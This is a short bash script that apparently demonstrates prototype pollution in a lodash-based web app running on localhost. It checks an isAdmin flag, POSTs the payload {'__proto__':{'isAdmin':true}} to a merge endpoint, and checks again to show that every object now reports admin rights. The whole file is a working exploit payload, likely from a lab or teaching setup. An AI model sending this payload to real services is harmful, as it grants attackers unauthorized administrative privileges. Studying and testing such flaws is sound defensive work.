#!/usr/bin/env bash
echo "=== Prototype Pollution via lodash ==="
echo ""
echo "--- Step 1: Check isAdmin before attack ---"
curl -s http://localhost:3000/api/check | jq .
echo ""
echo "--- Step 2: Send prototype pollution payload ---"
curl -s -X POST http://localhost:3000/api/merge \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"isAdmin":true}}' | jq .
echo ""
echo "--- Step 3: Check isAdmin AFTER attack (global pollution) ---"
curl -s http://localhost:3000/api/check | jq .
echo "(isAdmin should now be true for ALL objects!)"
